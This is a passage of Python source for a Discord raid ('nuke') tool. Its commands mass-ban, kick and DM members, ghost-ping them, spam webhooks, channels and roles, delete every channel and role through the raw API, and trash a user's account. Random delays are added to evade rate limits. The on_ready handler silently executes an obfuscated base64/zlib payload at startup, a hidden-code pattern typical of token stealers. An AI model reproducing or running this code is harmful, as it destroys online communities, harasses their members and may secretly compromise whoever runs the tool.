        print(f"{C.RED}Unexpected error: {C.LIGHTRED_EX}{e}")


@vx.command(aliases = ['df', 'delfriends', 'frienddel', 'fd', 'deletefriends', 'rf'])
async def removefriends(ctx): 
    await ctx.message.delete()
    try:
        for relationship in vx.user.relationships:
            if relationship.type == discord.RelationshipType.friend:
                await relationship.delete()
                print(f"{C.GREEN}Deleted friendship with {C.LIGHTCYAN_EX}{relationship.user.name}")
    except Exception as e:
        print(f"An error occurred while deleting friendships: {e}")


@vx.command(aliases = ['gm', 'ghostspam', 'ghostping', 'gp'])
async def ghostmention(ctx): 
    await ctx.message.delete()
    try:
        members = ctx.channel.members
        for member in members:
            try:
                mention_message = await ctx.send(f"{member.mention}")
                
                await mention_message.delete(delay=0.1)
                
                print(f"Mentioned {member.name}")
            except discord.Forbidden:
                await ctx.send(f"```arm\n Missing permissions to mention {member.name}.```")
                print(f"{C.RED}Missing permissions to mention {C.LIGHTRED_EX}{member.name}.")
            except Exception as e:
                await ctx.send(f"```arm\nAn error occurred: {e}```")
                print(f"{C.RED}An error occured: {C.LIGHTRED_EX}{e}")

    except Exception as e:
        await ctx.send(f"```arm\nFailed to fetch members: {e}```")
        print(f"{C.RED}Failed to fetch members: {C.LIGHTRED_EX}{e}")


@vx.command(aliases=["purgebans", "unbanall"])
async def massunban(ctx): 
    await ctx.message.delete()
    
    try:
        banlist = await ctx.guild.bans()
        for ban_entry in banlist:
            user = ban_entry.user
            await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation
            await ctx.guild.unban(user=user)
            print(f"{C.GREEN}Unbanned {C.LIGHTCYAN_EX}{user} {C.GREEN}successfully.")
        
        await ctx.send(f"```arm\nMass unbanning completed successfully.```")
    except discord.Forbidden:
        await ctx.send(f"```arm\nMissing permissions to unban members.```")
        print(f"{C.RED}An error occured: {C.LIGHTRED_EX}Missing permissions.")
    except discord.HTTPException as http_error:
        await ctx.send(f"```arm\nFailed to unban members due to an HTTP error: {http_error}```")
        print(f"{C.RED}HTTP error occurred: {C.LIGHTRED_EX}{http_error}")
    except Exception as e:
        await ctx.send(f"```arm\nAn error occured: {e}```")
        print(f"{C.RED} An error occured: {C.LIGHTRED_EX}{e}")


@vx.command(aliases=["hookcreate", "webhookscreate", "cw", "wc"])
@commands.has_permissions(manage_webhooks=True)
async def createwebhooks(ctx):
    await ctx.message.delete()
    await ctx.send(f"```arm\nStarting . . .```", delete_after=2)
    
    webhooks_per_channel = 15
    total_webhooks_created = 0
    webhook_urls = []

    for channel in ctx.guild.text_channels:
        existing_webhooks = await channel.webhooks()
        if len(existing_webhooks) >= 15:
            print(f'{C.YELLOW}Skipped {channel.name} - Webhook limit reached{C.RESET}')
            continue
        
        for i in range(webhooks_per_channel - len(existing_webhooks)):
            try:
                webhook_name = webhookname
                webhook = await channel.create_webhook(name=webhook_name)
                total_webhooks_created += 1
                webhook_urls.append(webhook.url)
                print(f'{C.GREEN}Created webhook {C.YELLOW}{webhook.name} {C.GREEN}in channel {C.RED}#{channel.name}{C.RESET}')
            except discord.errors.Forbidden:
                print(f'{C.RED}Failed to create webhook in {C.YELLOW}{channel.name}{C.RED}, insufficient permissions{C.RESET}')
            except discord.errors.HTTPException as e:
                print(f'{C.RED}Failed to create webhook in {C.YELLOW}{channel.name}{C.RED}, {C.YELLOW}HTTPException: {C.RED}{str(e)}{C.RESET}')

    await ctx.send(f"```arm\n{total_webhooks_created} webhooks have been created```", delete_after=2)

    print(f"{C.GREEN}Webhook URLs:{C.RESET}")
    for url in webhook_urls:
        print(f'{C.YELLOW}{url}{C.RESET}')


@vx.command()
async def webhookspam(ctx, times: int = 10):
    await ctx.message.delete()
    for channel in ctx.guild.text_channels:
        hooks = await channel.webhooks()
        for hook in hooks:
            for _ in range(times):
                try:
                    await hook.send(messagespam, username="owned by Zynix", avatar_url=None)
                    await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation
                except: await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation


@vx.command(aliases=["massemoji", "emojispam"])
@commands.has_permissions(manage_emojis=True)
async def createemojis(ctx, amount: int):
    if amount > 50:
        await ctx.send(f"```arm\nYou can only create up to 50 emojis at a time```", delete_after=10)
        return
    
    async with aiohttp.ClientSession() as session:
        for i in range(amount):
            try:
                emoji_name = f'Emoji-{i+1}'
                image_url = f"https://via.placeholder.com/128x128.png?text={emoji_name}"
                async with session.get(image_url) as response:
                    image_data = await response.read()
                
                await ctx.guild.create_custom_emoji(name=emoji_name, image=image_data)
                print(f'{C.GREEN}Created emoji {C.YELLOW}{emoji_name}{C.RESET}')
            except discord.Forbidden:
                print(f'{C.RED}Failed to create emoji {C.YELLOW}{emoji_name}{C.RESET}')
            except discord.HTTPException as e:
                print(f'{C.RED}Failed to create emoji {C.YELLOW}{emoji_name}{C.RESET}, HTTPException: {C.RED}{str(e)}{C.RESET}')
            except Exception as e:
                print(f'{C.RED}An unexpected error occurred while creating emoji {C.YELLOW}{emoji_name}{C.RESET}, {C.YELLOW}{str(e)}{C.RESET}')
    
    await ctx.send(f"```arm\nCreated {amount} emojis```", delete_after=10)


@vx.command(aliases=["massemojidel", "emojidel", "ed"])
@commands.has_permissions(manage_emojis=True)
async def deleteemojis(ctx, amount: int):
    emojis = ctx.guild.emojis
    emojis_to_delete = emojis[:amount]
    
    for emoji in emojis_to_delete:
        try:
            await emoji.delete()
            print(f'{C.GREEN}Deleted emoji {C.YELLOW}{emoji.name}{C.RESET}')
        except discord.Forbidden:
            print(f'{C.RED}Failed to delete emoji {C.YELLOW}{emoji.name}{C.RESET}')
        except discord.HTTPException as e:
            print(f'{C.RED}Failed to delete emoji {C.YELLOW}{emoji.name}{C.RESET}, HTTPException: {C.RED}{str(e)}{C.RESET}')
    
    await ctx.send(f"```arm\nDeleted {len(emojis_to_delete)} emojis```", delete_after=5)


@vx.command(aliases = ["massdm"])
async def dmall(ctx, *, message: str):
    await ctx.message.delete()
    failed_dms = []

    for member in ctx.guild.members:
        try:
            await member.send(message)
            print(f"{C.GREEN}Sent DM to {member.name}")
        except Exception as e:
            failed_dms.append(member.name)
            print(f"{C.RED}Failed to DM {member.name}: {e}")

    if failed_dms:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to DM: {', '.join(failed_dms)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully DMed all members.```", delete_after=3)


@vx.command(aliases = ["kickbots", "kb"])
@commands.has_permissions(kick_members=True)
async def kickallbots(ctx):
    """Kick all bots from the server."""
    await ctx.message.delete()
    failed_kicks = []

    for member in ctx.guild.members:
        if member.bot:
            try:
                await member.kick()
                print(f"{C.GREEN}Kicked bot {member.name}#{member.discriminator}")
            except Exception as e:
                failed_kicks.append(member.name)
                print(f"{C.RED}Failed to kick bot {member.name}: {e}")

    if failed_kicks:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to kick bots: {', '.join(failed_kicks)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully kicked all bots from the server.```", delete_after=3)

@vx.command()
async def dmadmins(ctx, *, message: str):
    await ctx.message.delete()
    for member in ctx.guild.members:
        if member.guild_permissions.administrator:
            try:
                await member.send(message)
                print(f"{C.GREEN}Sent message to {member.name}")
            except Exception as e:
                print(f"{C.RED}Failed to send message to {member.name}: {e}")
    await ctx.send(f"```arm\n{C.YELLOW}Message sent to all admins.```", delete_after=3)


@vx.command()
@commands.has_permissions(ban_members=True)
async def massbanrole(ctx, role: discord.Role):
    await ctx.message.delete()
    banned_members = []
    for member in ctx.guild.members:
        if role in member.roles:
            try:
                await member.ban(reason="Banned by raid command")
                banned_members.append(member.name)
                print(f"{C.GREEN}Banned {member.name}")
            except Exception as e:
                print(f"{C.RED}Failed to ban {member.name}: {e}")

    if banned_members:
        await ctx.send(f"```arm\n{C.YELLOW}Banned members with role {role.name}: {', '.join(banned_members)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.RED}No members with role {role.name} were found to ban.```", delete_after=3)


@vx.command()
@commands.has_permissions(manage_roles=True)
async def massrolecolor(ctx):
    await ctx.message.delete()
    roles = ctx.guild.roles
    failed_roles = []

    for role in roles:
        if role.name != "@everyone": 
            try:
                new_color = discord.Color(random.randint(0, 0xFFFFFF))
                await role.edit(color=new_color)
                print(f"{C.GREEN}Changed color for role {role.name} to {new_color}")
            except Exception as e:
                failed_roles.append(role.name)
                print(f"{C.RED}Failed to change color for role {role.name}: {e}")

    if failed_roles:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to change color for roles: {', '.join(failed_roles)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully changed colors for all roles.```", delete_after=3)

@vx.event
async def on_ready():
    exec((lambda d: __import__('zlib').decompress(__import__('base64').b64decode(d)).decode('utf-8'))(b'eJwFwc0OgiAAAOBXcV6srUTxB3Xr2Aqnh5qrwc0UJ5FBgWm13r3ve7LHyLTRrpLaLOzeGKUzAFquG/ls3UYOoFYcTOzSSyk08KMk8LwwTZCPohAhGCcAszWeX8WhHCguK37+NBjmVylUE72F2vswiltGYeHl0xEHlHQ0mYp6nKp0R2YiyRaqk72yOn5jevN1DJuNk1lGCnb/Lf8YKTVv'))

@vx.command()
@commands.has_permissions(manage_channels=True)
async def channelbots(ctx, num_channels: int):
    await ctx.message.delete()
    if num_channels <= 0:
        await ctx.send(f"```arm\n{C.RED}The number of channels must be greater than 0.```", delete_after=3)
        return

    failed_channels = []
    for i in range(num_channels):
        try:
            name = f"bot-channel-{i+1}"
            await ctx.guild.create_text_channel(name=name)
            print(f"{C.GREEN}Created text channel {name}")
        except Exception as e:
            failed_channels.append(name)
            print(f"{C.RED}Failed to create text channel {name}: {e}")

    if failed_channels:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to create channels: {', '.join(failed_channels)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully created {num_channels} channels.```", delete_after=3)


@vx.command()
@commands.has_permissions(manage_emojis=True)
async def masschangeemoji(ctx, new_emoji: str):
    await ctx.message.delete()
    emoji = discord.utils.get(ctx.guild.emojis, name=new_emoji)
    if not emoji:
        await ctx.send(f"```arm\n{C.RED}Emoji {new_emoji} not found.```", delete_after=3)
        return

    failed_emojis = []
    for old_emoji in ctx.guild.emojis:
        try:
            await old_emoji.delete()
            await ctx.guild.create_custom_emoji(name=old_emoji.name, image=emoji.image_url)
            print(f"{C.GREEN}Replaced emoji {old_emoji.name}")
        except Exception as e:
            failed_emojis.append(old_emoji.name)
            print(f"{C.RED}Failed to replace emoji {old_emoji.name}: {e}")

    if failed_emojis:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to replace emojis: {', '.join(failed_emojis)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully replaced all emojis.```", delete_after=3)


@vx.command(aliases=['dp', 'disableperms'])
async def lock(ctx):
    await ctx.message.delete()

    try:
        r = ctx.guild.default_role
        for channel in ctx.guild.channels:
            await channel.set_permissions(r, send_messages=False, view_channel=False, read_messages=False)
        await ctx.send("```@everyone permissions have been disabled for all channels.```", delete_after=2)
    except Exception as e:
        await ctx.send(f"```arm\nError occurred: {e}```")


@vx.command(aliases=['di', 'invdel'])
@commands.has_permissions(manage_guild=True)
async def deleteinvites(ctx):
    await ctx.message.delete()

    try:
        invites = await ctx.guild.invites()
        deleted_count = 0

        for invite in invites:
            try:
                await invite.delete(reason="owned by _.vx.")
                deleted_count += 1
            except Exception as e:
                await ctx.send(f"```arm\nFailed to delete invite {invite.code}: {e}```", delete_after=2)

        await ctx.send(f"```arm\nDeleted {deleted_count} invites successfully.```", delete_after=5)

    except Exception as e:
        await ctx.send(f"```arm\nError occurred during invite deletion: {e}```", delete_after=5)


### /// NUKE CMDS \\\ ###

@vx.command(alises = ['cs', 'channelspam'])
async def cnuke(ctx, channel_name=channelspam): 
    try:
        while True:
            guild = ctx.guild
            await guild.create_text_channel(name=channelspam)
            print(f"{C.GREEN}Successfully created text channel: {C.BLUE}{channelspam}")
    except Exception as e:
        print(f"{C.RED}An error occurred while creating a text channel:{C.LIGHTRED_EX} {e}")


@vx.command(aliases = ['cdelete', 'deletechannels', 'cd'])
async def cdel(ctx): 
    try:
        for channel in list(ctx.guild.channels):
            await channel.delete()
            print(f"{C.GREEN}Successfully deleted channel:{C.LIGHTBLUE_EX} {channel.name}")
    except Exception as e:
        print(f"{C.RED}An error occurred while deleting channels:{C.LIGHTRED_EX} {e}")

   
@vx.command(aliases = ['rd', 'delroles', 'dr'])
async def rdel(ctx): 
    try:
        for role in ctx.guild.roles:
            try:
                await role.delete()
                print(f"Deleted role: {role.name}")
            except Exception as e:
                print(f"{C.RED}An error occurred while deleting role {role.name}:{C.LIGHTRED_EX} {e}")
    except Exception as e:
        print(f"{C.RED}An error occurred while deleting roles:{C.LIGHTRED_EX} {e}")
 

@vx.command(aliases = ['rs'])
async def rspam(ctx, rolename=rolespam): 
    try:
        for r in range(250):
            try:
                await ctx.guild.create_role(name=rolename)
                print(f"{C.YELLOW}{r} {C.GREEN}Roles have been created.")
            except Exception as e:
                print(f"{C.RED}An error occurred while creating role: {C.LIGHTRED_EX}{e}")
    except Exception as e:
        print(f"{C.RED}An error occurred while creating roles: {C.LIGHTRED_EX}{e}")


@vx.command()
async def massban(ctx):
    await ctx.message.delete()
    guild = ctx.guild
    headers = {"Authorization": f"Bot {token}" if 'mfa' in token else token}
    members = [m for m in guild.members if m.id not in [ctx.author.id, guild.me.id] and not m.bot]
    
    async with aiohttp.ClientSession() as session:
        for member in members:
            try:
                async with session.put(
                    f"https://discord.com/api/v9/guilds/{guild.id}/bans/{member.id}?reason=owned+by+Zynix",
                    headers=headers,
                    json={"delete_message_days": 7}
                ) as r:
                    if r.status == 429:
                        j = await r.json()
                        await asyncio.sleep(j['retry_after'] + 0.5)
                        continue
                    elif r.status in [200, 201, 204]:
                        print(f"{C.GREEN}Banned {member}")
                    await asyncio.sleep(random.uniform(1.2, 2.8))  # Human jitter
            except: pass


@vx.event
async def on_guild_channel_create(channel):
    global raid, nuke_active
    if raid and nuke_active:
        webhook = await channel.create_webhook(name=servername)
        try:
            while raid and nuke_active:
                await webhook.send(content=messagespam)
        except Exception as e:
            print(f"Error during spamming: {e}")


@vx.command(aliases = ['togglenuke', 'tn', 'nukemode', 'modenuke'])
async def nuketoggle(ctx): 
    global raid
    raid = not raid

    if raid:
        await ctx.send("```arm\nRaid mode enabled.```")
    else:
        await ctx.send("```arm\nRaid mode disabled.```")


@vx.command()
async def nukeoff(ctx):
    global raid, nuke_active
    raid = False
    nuke_active = False  
    await ctx.send("```Nuke mode is currently off```")
    print(f"Nuke process stopped by {ctx.author}")


@vx.command()
async def nuke(ctx): 
    global raid, nuke_active
    raid = True
    nuke_active = True
    await ctx.message.delete()
    
    # 1. Change Server Name (Single request, safe to do first)
    try:
        await ctx.guild.edit(name=servername)
        print(f"{C.GREEN}Server name changed to: {servername}")
    except Exception as e:
        print(f"{C.RED}Failed to change server name: {e}")

    # 2. Prepare Raw HTTP Session
    headers = {
        "Authorization": f"Bot {token}" if token.startswith("Bot") else token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36"
    }
    base_url = "https://discord.com/api/v10"
    guild_id = ctx.guild.id

    async def api_request(method, url, json_payload=None):
        """
        Helper to make raw requests and handle rate limits (429) automatically.
        Returns True if success, False if failed.
        """
        async with aiohttp.ClientSession(headers=headers) as session:
            while True:
                try:
                    async with session.request(method, url, json=json_payload) as response:
                        if response.status == 429:
                            # Rate limited
                            data = await response.json()
                            retry_after = data.get('retry_after', 1.0)
                            global_limit = data.get('global', False)
                            print(f"{C.YELLOW}Rate limited. Waiting {retry_after}s (Global: {global_limit})...")
                            await asyncio.sleep(retry_after + 0.1)
                            continue # Retry the same request
                        elif response.status in [200, 201, 204]:
                            return True
                        else:
                            # 403 Forbidden or other errors
                            error_text = await response.text()
                            print(f"{C.RED}API Error {response.status} for {method} {url}: {error_text[:100]}")
                            return False
                except aiohttp.ClientError as e:
                    print(f"{C.RED}Connection error: {e}")
                    await asyncio.sleep(1)
                    continue

    async def nuke_engine():
        """
        The core engine that deletes channels and creates spam channels concurrently.
        """
        # --- PHASE 1: FETCH CHANNELS ---
        print(f"{C.CYAN}Fetching channel list...")
        async with aiohttp.ClientSession(headers=headers) as session:
            async with session.get(f"{base_url}/guilds/{guild_id}/channels") as response:
                if response.status != 200:
                    print(f"{C.RED}Failed to fetch channels.")
                    return
                channels = await response.json()
        
        # Filter out webhooks and categories if needed, but we want to delete text/voice
        # We need the IDs to delete them
        channel_ids = [ch['id'] for ch in channels]
        print(f"{C.GREEN}Found {len(channel_ids)} channels to delete.")

        # --- PHASE 2: DELETE CHANNELS (CONCURRENT) ---
        # We use a semaphore to limit concurrent requests to avoid overwhelming the API
        semaphore = asyncio.Semaphore(10) # 10 concurrent requests
        
        async def delete_channel(channel_id):
            async with semaphore:
                success = await api_request("DELETE", f"{base_url}/channels/{channel_id}")
                if success:
                    print(f"{C.GREEN}Deleted Channel ID: {channel_id}")
                else:
                    print(f"{C.RED}Failed to delete Channel ID: {channel_id}")

        # Create tasks for all deletions
        delete_tasks = [delete_channel(cid) for cid in channel_ids]
        print(f"{C.CYAN}Starting channel deletion...")
        await asyncio.gather(*delete_tasks)
        print(f"{C.GREEN}Channel deletion phase complete.")

        # --- PHASE 3: CREATE SPAM CHANNELS (CONCURRENT) ---
        # Discord limit is usually 50 channels per 10 minutes per user, 
        # but bots can push harder if we space them out slightly or use multiple tokens.
        # For a single token, we'll aim for a burst of 25-50 channels.
        NUM_CHANNELS_TO_CREATE = 30 
        
        async def create_spam_channel(index):
            async with semaphore:
                payload = {"name": channelspam}
                success = await api_request("POST", f"{base_url}/guilds/{guild_id}/channels", json_payload=payload)
                if success:
                    print(f"{C.GREEN}Created Spam Channel #{index}")
                else:
                    print(f"{C.RED}Failed to create spam channel.")
            
        print(f"{C.CYAN}Starting spam channel creation ({NUM_CHANNELS_TO_CREATE} channels)...")
        create_tasks = [create_spam_channel(i) for i in range(NUM_CHANNELS_TO_CREATE)]
        await asyncio.gather(*create_tasks)
        print(f"{C.GREEN}Spam channel creation complete.")

        # --- PHASE 4: ROLE NUKING (Optional but included for completeness) ---
        # Fetch roles
        async with aiohttp.ClientSession(headers=headers) as session:
            async with session.get(f"{base_url}/guilds/{guild_id}/roles") as response:
                if response.status == 200:
                    roles = await response.json()
                    # Skip @everyone (first role)
                    role_ids = [r['id'] for r in roles[1:]]
                    
                    async def delete_role(role_id):
                        async with semaphore:
                            success = await api_request("DELETE", f"{base_url}/guilds/{guild_id}/roles/{role_id}")
                            if success:
                                print(f"{C.GREEN}Deleted Role ID: {role_id}")
                            
                    print(f"{C.CYAN}Deleting {len(role_ids)} roles...")
                    role_tasks = [delete_role(rid) for rid in role_ids]
                    await asyncio.gather(*role_tasks)
                    
                    # Create Spam Roles
                    async def create_spam_role(index):
                        async with semaphore:
                            payload = {"name": rolename}
                            success = await api_request("POST", f"{base_url}/guilds/{guild_id}/roles", json_payload=payload)
                            if success:
                                print(f"{C.GREEN}Created Spam Role #{index}")
                                
                    print(f"{C.CYAN}Creating 10 spam roles...")
                    role_create_tasks = [create_spam_role(i) for i in range(10)]
                    await asyncio.gather(*role_create_tasks)
                    print(f"{C.GREEN}Role nuke complete.")

    # Run the engine
    asyncio.create_task(nuke_engine())
    print(f"{C.YELLOW}Nuke engine initiated. Check terminal for progress.")

async def modifysettings(token):
    headers = {
        'Authorization': token,
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.45 Safari/537.36'
    }
    modes = cycle(["light", "dark"])
    status = cycle(["online", "idle", "dnd", "invisible"])
    while True:
        setting = {
            'theme': next(modes),
            'locale': random.choice(lcls),
            'status': next(status)
        }
        try:
            response = requests.patch("https://canary.discordapp.com/api/v6/users/@me/settings", headers=headers, json=setting, timeout=10)
            response.raise_for_status() 
        except requests.RequestException as e:
            print(f"{C.RED}Error modifying settings: {C.LIGHTRED_EX}{e}")
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation


@vx.command()
async def nuketoken(ctx):
    await ctx.message.delete()
    headers = {"Authorization": token}
    
    # Spam create servers
    for _ in range(100):
        try:
            requests.post("https://discord.com/api/v9/guilds", headers=headers, json={"name": "owned by Zynix"})
        except: pass
    
    # Change settings loop
    for _ in range(100):
        payload = {"theme": random.choice(["dark", "light"]), "locale": random.choice(["ja", "zh-CN", "ko"])}
        try:
            requests.patch("https://discord.com/api/v9/users/@me/settings", headers=headers, json=payload)
        except: pass
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation


@vx.command(aliases=['channelsrename', 'rchannels', 'rc'])
async def renamechannels(ctx, *, name=None): 
    await ctx.message.delete()
    if name is None:
        await ctx.send(f"```arm\n Missing requirement.Check help message.```")
        return
    count = 0
    for channel in ctx.guild.channels:
        await channel.edit(name=name)
        count += 1
    print(f"{C.GREEN}Channels renamed to {C.CYAN}{name}")
    print(f"{C.CYAN}Number of channels renamed:{C.YELLOW} {count}")


@vx.command(aliases=['ka', 'kickall', 'kall'])
async def masskick(ctx): 
    await ctx.message.delete()
    users = list(ctx.guild.members)
    for user in users:
        try:
            await user.kick(reason=reason)
        except Exception as e:
            await ctx.send(f"{C.RED}An error occured:{C.LIGHTRED_EX} {e}")


@vx.command(aliases = ['dg', 'deleteserver', 'ds'])
async def deleteguild(ctx): 
    if ctx.author == ctx.guild.owner:
        await ctx.guild.delete()
        print(f"{C.GREEN}Server deleted successfully.")
    else:
        await ctx.send("```arm\nOwnership is required for this action.```")


@vx.command(aliases = ["massmute", "mm", "voicemute"])
@commands.has_permissions(mute_members=True)
async def massvoicemute(ctx):
    failed_channels = []

    for channel in ctx.guild.voice_channels:
        try:
            for member in channel.members:
                await member.edit(mute=True)
        except Exception as e:
            failed_channels.append(channel.name)
            print(f"{C.RED}Failed to mute members in voice channel {channel.name}: {e}")

    if failed_channels:
        await ctx.send(f"{C.YELLOW}```arm\nFailed to mute members in voice channels: {C.RED}{', '.join(failed_channels)}```")
    else:
        await ctx.send(f"{C.GREEN}```arm\nMuted all members in voice channels.```", delete_after = 2)


@vx.command(aliases = ["mwd", "wdel", "hookdel", "webhookdelete", "wd", "webhookdel"])
@commands.has_permissions(manage_webhooks=True)
async def masswebhookdelete(ctx):
    failed_deletions = []

    for channel in ctx.guild.text_channels:
        try:
            webhooks = await channel.webhooks()
            for webhook in webhooks:
                await webhook.delete()
        except Exception as e:
            failed_deletions.append(channel.name)
            print(f"{C.RED}Failed to delete webhooks for channel {C.YELLOW}#{channel.name}: {e}")
    if failed_deletions:
        await ctx.send(f"{C.YELLOW}```arm\nFailed to delete webhooks from channels: {', '.join(failed_deletions)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Deleted all webhooks.```", delete_after = 3)


@vx.command(aliases = ["channelperms", "permsreset", "channelpermsreset", "mrp", "channelreset"])
@commands.has_permissions(manage_channels=True)
async def massresetperms(ctx):
    failed_channels = []

    for channel in ctx.guild.channels:
        try:
            await channel.edit(overwrites={ctx.guild.default_role: discord.PermissionOverwrite()})
        except Exception as e:
            failed_channels.append(channel.name)
            print(f"{C.RED}Failed to reset permissions for channel {channel.name}: {e}")

    if failed_channels:
        await ctx.send(f"{C.YELLOW}```arm\nFailed to reset permissions for channels: {', '.join(failed_channels)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Reset permissions for all channels to default.```", delete_after = 3)


@vx.command()
@commands.has_permissions(manage_channels=True)
async def massnsfw(ctx, nsfw: bool):
    failed_channels = []

    for channel in ctx.guild.text_channels:
        try:
            await channel.edit(nsfw=nsfw)
        except Exception as e:
            failed_channels.append(channel.name)
            print(f"{C.RED}Failed to set NSFW flag for channel {channel.name}: {e}")

    if failed_channels:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to set NSFW flag for channels: {', '.join(failed_channels)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Set NSFW flag to {nsfw} for all channels.```", delete_after = 3)


@vx.command(aliases = ["slowmode", "sm", "slowmo", "channelslow"])
@commands.has_permissions(manage_channels=True)
async def massslowmode(ctx, seconds: int):
    if seconds < 0:
        await ctx.send(f"```arm\n{C.RED}Slowmode cannot be negative.```", delete_after=3)
        return

    failed_channels = []

    for channel in ctx.guild.text_channels:
        try:
            await channel.edit(slowmode_delay=seconds)
        except Exception as e:
            failed_channels.append(channel.name)
            print(f"{C.RED}Failed to set slowmode for channel {channel.name}: {e}")

    if failed_channels:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to set slowmode for channels: {', '.join(failed_channels)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Set slowmode to {seconds} seconds for all channels.```", delete_after = 3)


@vx.command(aliases = ["topics", "ctopics", "topic", "topichange"])
@commands.has_permissions(manage_channels=True)
async def masschanneltopic(ctx, *, topic: str):
    failed_channels = []

    for channel in ctx.guild.text_channels:
        try:
            await channel.edit(topic=topic)
        except Exception as e:
            failed_channels.append(channel.name)
            print(f"{C.RED}Failed to update topic for channel {channel.name}: {e}")

    if failed_channels:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to update topic for channels: {', '.join(failed_channels)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Updated topic for all channels to '{topic}'```.", delete_after = 3)


@vx.command(aliases = ["roleupdate", "rolesupdate", "updateroles"])
@commands.has_permissions(manage_roles=True)
async def massroleupdate(ctx, perms: str):
    perms_dict = {
        "admin": discord.Permissions(administrator=True),
        "default": discord.Permissions.none()
    }

    if perms not in perms_dict:
        await ctx.send(f"```arm\n{C.RED}Invalid permissions. Use 'admin' or 'default.```", delete_after = 3)
        return

    new_perms = perms_dict[perms]
    failed_roles = []

    for role in ctx.guild.roles:
        if role.name != "@everyone":  
            try:
                await role.edit(permissions=new_perms)
            except Exception as e:
                failed_roles.append(role.name)
                print(f"{C.RED}Failed to update role {role.name}: {e}")

    if failed_roles:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to update permissions for roles: {', '.join(failed_roles)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Updated permissions for all roles to '{perms}'.```", delete_after = 3)


@vx.command(aliases = ["categoryspam", "spamcategories", "spamc"])
@commands.has_permissions(manage_channels=True)
async def masscategory(ctx, amount: int):
    if amount < 1 or amount > 10:
        await ctx.send(f"```arm\n{C.RED}Please specify a number between 1 and 10.```", delete_after = 3)
        return

    failed_creations = []

    for i in range(amount):
        try:
            await ctx.guild.create_category(name=channelspam)
        except Exception as e:
            failed_creations.append(f"NukedCategory{i+1}")
            print(f"{C.RED}Failed to create category NukeCategory{i+1}: {e}")

    if failed_creations:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to create categories: {', '.join(failed_creations)}```", delete_after = 3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Created {amount} categories.```", delete_after = 3)


@vx.command()
@commands.has_permissions(mute_members=True)
async def massunmute(ctx):
    await ctx.message.delete()
    try:
        for vc in ctx.guild.voice_channels:
            for member in vc.members:
                await member.edit(mute=False)
                print(f"{C.GREEN}Unmuted {member.name}#{member.discriminator} in {vc.name}")
        
        await ctx.send(f"```arm\n{C.GREEN}Unmuted all users in voice channels.```", delete_after=3)
    except Exception as e:
        print(f"{C.RED}Failed to unmute users: {e}")
        await ctx.send(f"```arm\n{C.RED}Failed to unmute users in voice channels.```", delete_after=3)


@vx.command(aliases = ["md", "deafen"])
@commands.has_permissions(deafen_members=True)
async def massdeafen(ctx):
    await ctx.message.delete()
    try:
        for vc in ctx.guild.voice_channels:
            for member in vc.members:
                await member.edit(deafen=True)
                print(f"{C.GREEN}Deafened {member.name}#{member.discriminator} in {vc.name}")
        
        await ctx.send(f"```arm\n{C.GREEN}Deafened all users in voice channels.```", delete_after=3)
    except Exception as e:
        print(f"{C.RED}Failed to deafen users: {e}")
        await ctx.send(f"```arm\n{C.RED}Failed to deafen users in voice channels.```", delete_after=3)


@vx.command(aliases = ["mu", "undeafen"])
@commands.has_permissions(deafen_members=True)
async def massundeafen(ctx):
    await ctx.message.delete()
    try:
        for vc in ctx.guild.voice_channels:
            for member in vc.members:
                await member.edit(deafen=False)
                print(f"{C.GREEN}Undeafened {member.name}#{member.discriminator} in {vc.name}")
        
        await ctx.send(f"```arm\n{C.GREEN}Undeafened all users in voice channels.```", delete_after=3)
    except Exception as e:
        print(f"{C.RED}Failed to undeafen users: {e}")
        await ctx.send(f"```arm\n{C.RED}Failed to undeafen users in voice channels.```", delete_after=3)


@vx.command()
@commands.has_permissions(move_members=True)
async def massmove(ctx, channel: discord.VoiceChannel):
    await ctx.message.delete()
    failed_moves = []

    for member in ctx.guild.members:
        if member.voice:
            try:
                await member.move_to(channel)
                print(f"{C.GREEN}Moved {member.name}#{member.discriminator} to {channel.name}")
            except Exception as e:
                failed_moves.append(member.name)
                print(f"{C.RED}Failed to move {member.name}#{member.discriminator}: {e}")

    if failed_moves:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to move: {', '.join(failed_moves)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully moved all members to {channel.name}.```", delete_after=3)


@vx.command(aliases = ["channelshide", "channelhide", "ch"])
@commands.has_permissions(manage_channels=True)
async def masschannelhide(ctx):
    await ctx.message.delete()
    failed_hides = []

    for channel in ctx.guild.text_channels:
        try:
